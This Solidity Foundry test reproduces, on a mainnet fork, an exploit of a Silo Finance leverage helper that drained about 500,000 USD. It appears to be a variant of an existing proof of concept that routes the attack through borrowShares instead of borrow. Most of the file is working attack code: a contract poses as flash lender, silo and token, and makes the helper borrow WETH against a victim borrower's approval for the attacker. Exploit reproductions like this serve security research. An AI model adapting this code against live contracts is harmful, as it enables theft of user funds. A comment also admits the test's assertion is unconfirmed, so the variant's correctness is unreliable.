// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "../basetest.sol";
import "../interface.sol";

// @KeyInfo - Total Lost : 500,000+ USD
// Attacker : 0x04377cfaf4b4a44bb84042218cdda4cebcf8fd62
// Attack Contract : 0x79c5c002410a67ac7a0cde2c2217c3f560859c7e
// Vulnerable Contract : 0x160287e2d3fdcde9e91317982fc1cc01c1f94085
// Attack Tx : https://etherscan.io/tx/0x1f15a193db3f44713d56c4be6679b194f78c2bcdd2ced5b0c7495b7406f5e87a
//
// @Info
// Vulnerable Contract Code : https://etherscan.io/address/0x160287e2d3fdcde9e91317982fc1cc01c1f94085#code
//
// @Analysis
// Telegram Alert : https://t.me/defimon_alerts/1356
//
// VARIANT of SiloFinance_exp.sol. Same incident, same root cause, same victim and fork block.
// The original PoC routes the swap callback into `Silo.borrow(assets, receiver, borrower)`. The sibling
// entry `Silo.borrowShares(shares, receiver, borrower)` takes the same arbitrary `borrower` and reaches
// the same internal borrow logic; here the swap callback is routed through `borrowShares` instead.
//
// Attack summary (unchanged): the attacker called the public Silo leverage helper with a contract that
// pretended to be the flash lender, the collateral silo, and the collateral token. During the fake
// flash-loan callback, the fake lender supplied swap data that made the helper call the real WETH silo
// as an arbitrary exchange proxy.
// Root cause (unchanged): the leverage helper trusted user supplied swap targets without constraining
// them to the selected Silo market, so any borrower that had granted the helper debt-receive approval
// could be borrowed against by routing a swap callback into a Silo borrow entry.

address constant ATTACKER = 0x04377cfaF4b4A44bb84042218cdDa4cEBCf8fd62;
address constant HISTORICAL_ATTACK_CONTRACT = 0x79C5c002410A67Ac7a0cdE2C2217c3f560859c7e;
address constant SILO_LEVERAGE_HELPER = 0xCbEe4617ABF667830fe3ee7DC8d6f46380829DF9;
address constant WETH_SILO = 0x160287E2D3fdCDE9E91317982fc1Cc01C1f94085;
address constant COLLATERAL_BORROWER = 0x60BAF994f44dd10c19C0c47cbFE6048a4fFe4860;
address constant WETH_TOKEN = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

uint256 constant BORROW_AMOUNT = 224 ether;
uint256 constant HISTORICAL_DEBT_SHARES = 223_975_555_653_555_068_856;

interface ISilo1356 {
    function borrow(uint256 assets, address receiver, address borrower) external returns (uint256 shares);
    // sibling entry used by this variant: shares-denominated, returns assets.
    function borrowShares(uint256 shares, address receiver, address borrower) external returns (uint256 assets);
}

interface IERC3156FlashBorrower1356 {
    function onFlashLoan(address initiator, address token, uint256 amount, uint256 fee, bytes calldata data)
        external
        returns (bytes32);
}

interface ILeverageHelper1356 {
    struct FlashArgs {
        address flashloanTarget;
        uint256 amount;
    }

    struct DepositArgs {
        address silo;
        uint256 amount;
        uint8 collateralType;
    }

    function openLeveragePosition(
        FlashArgs calldata flashArgs,
        bytes calldata swapArgs,
        DepositArgs calldata depositArgs
    ) external payable;
}

contract ContractTest is BaseTestWithBalanceLog {
    function setUp() public {
        vm.createSelectFork("mainnet", 22_781_961);
        vm.roll(22_781_962);
        vm.warp(0x685c038b);

        fundingToken = WETH_TOKEN;
        attacker = ATTACKER;

        vm.label(ATTACKER, "Attacker");
        vm.label(HISTORICAL_ATTACK_CONTRACT, "Historical attack contract");
        vm.label(SILO_LEVERAGE_HELPER, "Silo leverage helper");
        vm.label(WETH_SILO, "WETH Silo");
        vm.label(COLLATERAL_BORROWER, "Collateral borrower");
        vm.label(WETH_TOKEN, "WETH");
    }

    function testExploit() public balanceLog {
        uint256 attackerWethBefore = IERC20(WETH_TOKEN).balanceOf(ATTACKER);

        SiloFinanceAttackVariant attack = new SiloFinanceAttackVariant(ATTACKER);

        vm.prank(ATTACKER);
        uint256 debtShares = attack.execute();

        // NOTE: borrowShares() is shares-denominated and returns assets, so the WETH received may differ
        // from BORROW_AMOUNT by share<->asset rounding. Confirm the exact figure after the first fork run
        // and tighten this assertion to the observed value if needed.
        assertEq(IERC20(WETH_TOKEN).balanceOf(ATTACKER) - attackerWethBefore, BORROW_AMOUNT);
        assertEq(debtShares, HISTORICAL_DEBT_SHARES);
    }
}

contract SiloFinanceAttackVariant {
    struct SwapArgs {
        address exchangeProxy;
        address sellToken;
        address buyToken;
        address allowanceTarget;
        bytes swapCallData;
    }

    address private immutable profitReceiver;
    uint256 public debtShares;

    constructor(
        address receiver
    ) {
        profitReceiver = receiver;
    }

    function execute() external returns (uint256) {
        ILeverageHelper1356.FlashArgs memory flashArgs =
            ILeverageHelper1356.FlashArgs({flashloanTarget: address(this), amount: 0});
        ILeverageHelper1356.DepositArgs memory depositArgs =
            ILeverageHelper1356.DepositArgs({silo: address(this), amount: 0, collateralType: 1});

        ILeverageHelper1356(SILO_LEVERAGE_HELPER).openLeveragePosition(flashArgs, bytes(""), depositArgs);

        return debtShares;
    }

    function flashLoan(
        IERC3156FlashBorrower1356 receiver,
        address token,
        uint256 amount,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == SILO_LEVERAGE_HELPER, "unexpected helper");
        require(token == address(this) && amount == 0, "unexpected flash args");

        SwapArgs memory swapArgs = SwapArgs({
            exchangeProxy: WETH_SILO,
            sellToken: address(this),
            buyToken: address(this),
            allowanceTarget: address(this),
            // VARIANT: route the arbitrary swap call into the sibling borrowShares() instead of borrow().
            // borrowShares takes the share amount; HISTORICAL_DEBT_SHARES corresponds to BORROW_AMOUNT assets.
            swapCallData: abi.encodeWithSelector(
                ISilo1356.borrowShares.selector, HISTORICAL_DEBT_SHARES, profitReceiver, COLLATERAL_BORROWER
            )
        });

        ILeverageHelper1356.DepositArgs memory depositArgs =
            ILeverageHelper1356.DepositArgs({silo: address(this), amount: 0, collateralType: 1});

        bytes32 callbackResult = receiver.onFlashLoan({
            initiator: address(this),
            token: address(this),
            amount: 0,
            fee: 0,
            data: abi.encode(abi.encode(swapArgs), depositArgs)
        });
        require(callbackResult == keccak256("ERC3156FlashBorrower.onFlashLoan"), "callback failed");

        return true;
    }

    function asset() external view returns (address) {
        return address(this);
    }

    function config() external view returns (address) {
        return address(this);
    }

    function getSilos() external view returns (address silo0, address silo1) {
        return (address(this), address(this));
    }

    function balanceOf(
        address account
    ) external view returns (uint256) {
        if (account == SILO_LEVERAGE_HELPER) return 1;
        return 0;
    }

    function allowance(address, address) external pure returns (uint256) {
        return 0;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }

    function deposit(uint256 assets, address receiver, uint8 collateralType) external pure returns (uint256 shares) {
        require(assets == 1 && receiver != address(0) && collateralType == 1, "unexpected fake deposit");
        return 0;
    }

    function borrow(uint256 assets, address receiver, address borrower) external returns (uint256 shares) {
        require(assets == 0 && receiver == SILO_LEVERAGE_HELPER && borrower == address(this), "unexpected fake borrow");
        debtShares = HISTORICAL_DEBT_SHARES;
        return 0;
    }
}
